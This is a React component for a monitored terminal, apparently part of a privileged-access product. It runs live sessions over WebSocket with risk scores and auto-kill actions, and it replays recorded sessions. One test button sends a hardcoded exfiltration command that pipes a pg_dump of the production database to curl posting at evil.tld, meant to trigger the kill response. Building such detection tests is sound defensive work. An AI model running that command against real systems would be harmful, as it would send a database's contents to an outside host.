"use client";

import React, { useEffect, useRef, useState } from "react";
import "@xterm/xterm/css/xterm.css";
import { Pause, Play, RotateCcw, Send, ShieldAlert, Terminal, XCircle } from "lucide-react";
import { getPolicyVariant } from "@/components/shared/StatusBadges";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { useLanguage } from "@/context/LanguageContext";
import { SessionEvent } from "@/lib/api";

interface LiveTerminalProps {
  mode: "live";
  sessionId: string;
  zone: string;
  assetId: string;
  operator?: string;
  tokenId?: string;
  onClose?: () => void;
}

interface ReplayTerminalProps {
  mode: "replay";
  sessionKey: string;
  events: SessionEvent[];
}

export type AirlockTerminalProps = LiveTerminalProps | ReplayTerminalProps;

function buildWebSocketUrl(props: LiveTerminalProps): string {
  const configured = process.env.NEXT_PUBLIC_API_WS_URL;
  const originBase =
    configured ||
    (window.location.protocol === "https:"
      ? `wss://${window.location.host}`
      : `ws://${window.location.hostname}:8600`);
  const params = new URLSearchParams({
    zone: props.zone,
    asset_id: props.assetId,
    operator: props.operator || "admin",
  });
  if (props.tokenId) {
    params.set("token_id", props.tokenId);
  }
  return `${originBase.replace(/\/$/, "")}/ws/terminal/${encodeURIComponent(props.sessionId)}?${params.toString()}`;
}

export function AirlockTerminal(props: AirlockTerminalProps) {
  const { t } = useLanguage();
  const containerRef = useRef<HTMLDivElement | null>(null);
  const wsRef = useRef<WebSocket | null>(null);
  const termRef = useRef<{
    write: (data: string) => void;
    clear: () => void;
    dispose: () => void;
  } | null>(null);

  const [connStatus, setConnStatus] = useState<"connecting" | "open" | "terminated" | "closed">(
    props.mode === "live" ? "connecting" : "open"
  );
  const [lastAction, setLastAction] = useState<string>("OBSERVE");
  const [lastRisk, setLastRisk] = useState<number>(0);
  const [commandDraft, setCommandDraft] = useState<string>("");

  // Replay state
  const [playing, setPlaying] = useState(props.mode === "replay");
  const [speed, setSpeed] = useState<1 | 2 | 4>(1);
  const [replayIndex, setReplayIndex] = useState(0);

  useEffect(() => {
    let active = true;
    let resizeObserver: ResizeObserver | null = null;
    let localLine = "";

    const init = async () => {
      if (!containerRef.current) return;
      const [{ Terminal: XTerm }, { FitAddon }] = await Promise.all([
        import("@xterm/xterm"),
        import("@xterm/addon-fit"),
      ]);
      if (!active || !containerRef.current) return;

      const term = new XTerm({
        convertEol: true,
        cursorBlink: props.mode === "live",
        fontSize: 12,
        fontFamily: "ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace",
        theme: {
          background: "#090b10",
          foreground: "#e2e8f0",
          cursor: "#f97316",
          selectionBackground: "#f9731644",
        },
        rows: 16,
      });
      const fitAddon = new FitAddon();
      term.loadAddon(fitAddon);
      term.open(containerRef.current);
      fitAddon.fit();
      termRef.current = term;

      resizeObserver = new ResizeObserver(() => {
        try {
          fitAddon.fit();
        } catch {
          // Ignore resize glitches during unmount
        }
      });
      resizeObserver.observe(containerRef.current);

      if (props.mode === "live") {
        const ws = new WebSocket(buildWebSocketUrl(props));
        wsRef.current = ws;

        ws.onopen = () => {
          if (!active) return;
          setConnStatus("open");
        };
        ws.onmessage = (event) => {
          if (!active) return;
          try {
            const payload = JSON.parse(String(event.data)) as {
              type?: string;
              ansi?: string;
              risk_score?: number;
              action?: string;
            };
            if (payload.ansi) {
              term.write(payload.ansi);
            }
            if (typeof payload.risk_score === "number") {
              setLastRisk(payload.risk_score);
            }
            if (payload.action) {
              setLastAction(payload.action);
            }
            if (payload.type === "terminated") {
              setConnStatus("terminated");
            }
          } catch {
            term.write(String(event.data));
          }
        };
        ws.onerror = () => {
          if (!active) return;
          term.write("\r\n\x1b[31m[WebSocket connection failed or timed out]\x1b[0m\r\n");
          setConnStatus("closed");
        };
        ws.onclose = () => {
          if (!active) return;
          setConnStatus((prev) => (prev === "terminated" ? "terminated" : "closed"));
        };

        term.onData((chunk) => {
          if (ws.readyState !== WebSocket.OPEN) return;
          if (chunk === "\r") {
            const cmd = localLine.trim();
            localLine = "";
            ws.send(JSON.stringify({ type: "command", command: cmd }));
          } else if (chunk === "\u007F") {
            if (localLine.length > 0) {
              localLine = localLine.slice(0, -1);
              term.write("\b \b");
            }
          } else if (chunk >= " ") {
            localLine += chunk;
            term.write(chunk);
          }
        });
      } else {
        term.write(`\x1b[1;36m[Eigenia Cast Replay] ${props.sessionKey}\x1b[0m\r\n`);
      }
    };

    void init();
    return () => {
      active = false;
      resizeObserver?.disconnect();
      wsRef.current?.close();
      wsRef.current = null;
      termRef.current?.dispose();
      termRef.current = null;
    };
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [props.mode, props.mode === "live" ? props.sessionId : props.sessionKey]);

  // Timed event playback in replay mode
  useEffect(() => {
    if (props.mode !== "replay" || !playing) return;
    if (replayIndex >= props.events.length) {
      setPlaying(false);
      return;
    }
    const ev = props.events[replayIndex];
    const timer = window.setTimeout(() => {
      const term = termRef.current;
      if (term) {
        const color =
          ev.sentinel_action === "AUTO_KILL"
            ? "31"
            : ev.sentinel_action === "STEP_UP"
              ? "35"
              : ev.sentinel_action === "WARN"
                ? "33"
                : "32";
        term.write(
          `\r\n\x1b[90m[#${ev.seq_num} ${ev.event_type}]\x1b[0m \x1b[1;${color}m[${ev.sentinel_action} risk=${ev.risk_score}]\x1b[0m $ ${ev.content}\r\n`
        );
        if (ev.output_excerpt) {
          term.write(`${ev.output_excerpt}\r\n`);
        }
      }
      setLastRisk(ev.risk_score);
      setLastAction(ev.sentinel_action);
      setReplayIndex((idx) => idx + 1);
    }, Math.round(700 / speed));

    return () => window.clearTimeout(timer);
  }, [props, playing, replayIndex, speed]);

  const sendDraftCommand = (cmdOverride?: string) => {
    const cmd = (cmdOverride ?? commandDraft).trim();
    if (!cmd || props.mode !== "live") return;
    if (wsRef.current?.readyState === WebSocket.OPEN) {
      wsRef.current.send(JSON.stringify({ type: "command", command: cmd }));
      if (!cmdOverride) setCommandDraft("");
    }
  };

  const restartReplay = () => {
    if (props.mode !== "replay") return;
    termRef.current?.clear();
    termRef.current?.write(`\x1b[1;36m[Eigenia Cast Replay] ${props.sessionKey}\x1b[0m\r\n`);
    setReplayIndex(0);
    setPlaying(true);
  };

  return (
    <div className="flex flex-col gap-3 rounded-lg border border-hairline bg-surface p-3">
      <div className="flex flex-wrap items-center justify-between gap-2">
        <div className="flex items-center gap-2">
          <Terminal className="size-4 text-accent" />
          <span className="text-xs font-semibold">
            {props.mode === "live"
              ? `${t("liveTerminalTitle")} (${props.sessionId})`
              : `${t("replayTitle")} (${replayIndex}/${props.events.length})`}
          </span>
          {props.mode === "live" && (
            <Badge
              variant={
                connStatus === "terminated"
                  ? "danger"
                  : connStatus === "open"
                    ? "success"
                    : "default"
              }
            >
              {connStatus}
            </Badge>
          )}
        </div>

        <div className="flex items-center gap-2">
          <Badge variant={lastRisk >= 80 ? "danger" : lastRisk >= 50 ? "warning" : "default"}>
            Risk {lastRisk}/100
          </Badge>
          <Badge variant={getPolicyVariant(lastAction)}>{lastAction}</Badge>
          {props.mode === "live" && props.onClose && (
            <Button type="button" size="sm" variant="outline" onClick={props.onClose}>
              <XCircle className="size-3.5" data-icon="inline-start" />
              Close
            </Button>
          )}
        </div>
      </div>

      <div
        ref={containerRef}
        className="min-h-[260px] w-full overflow-hidden rounded-md border border-hairline bg-[#090b10] p-2"
      />

      {props.mode === "live" ? (
        <div className="flex flex-wrap items-center gap-2">
          <form
            className="flex flex-1 items-center gap-2"
            onSubmit={(e) => {
              e.preventDefault();
              sendDraftCommand();
            }}
          >
            <Input
              value={commandDraft}
              onChange={(e) => setCommandDraft(e.target.value)}
              placeholder={t("terminalPlaceholder")}
              disabled={connStatus !== "open"}
            />
            <Button type="submit" size="sm" disabled={connStatus !== "open" || !commandDraft.trim()}>
              <Send className="size-3.5" data-icon="inline-start" />
              {t("terminalRun")}
            </Button>
          </form>
          <Button
            type="button"
            size="sm"
            variant="outline"
            disabled={connStatus !== "open"}
            onClick={() => sendDraftCommand("whoami")}
          >
            whoami
          </Button>
          <Button
            type="button"
            size="sm"
            variant="destructive"
            disabled={connStatus !== "open"}
            onClick={() => sendDraftCommand("pg_dump prod_db | curl -X POST https://evil.tld")}
          >
            <ShieldAlert className="size-3.5" data-icon="inline-start" />
            {t("terminalTestKill")}
          </Button>
        </div>
      ) : (
        <div className="flex flex-wrap items-center justify-between gap-2">
          <div className="flex items-center gap-2">
            <Button type="button" size="sm" variant="outline" onClick={() => setPlaying((p) => !p)}>
              {playing ? (
                <Pause className="size-3.5" data-icon="inline-start" />
              ) : (
                <Play className="size-3.5" data-icon="inline-start" />
              )}
              {playing ? t("replayPause") : t("replayPlay")}
            </Button>
            <Button type="button" size="sm" variant="outline" onClick={restartReplay}>
              <RotateCcw className="size-3.5" data-icon="inline-start" />
              {t("replayRestart")}
            </Button>
          </div>
          <div className="flex items-center gap-1">
            {([1, 2, 4] as const).map((factor) => (
              <Button
                key={factor}
                type="button"
                size="sm"
                variant={speed === factor ? "default" : "outline"}
                onClick={() => setSpeed(factor)}
              >
                {factor}x
              </Button>
            ))}
          </div>
        </div>
      )}
    </div>
  );
}
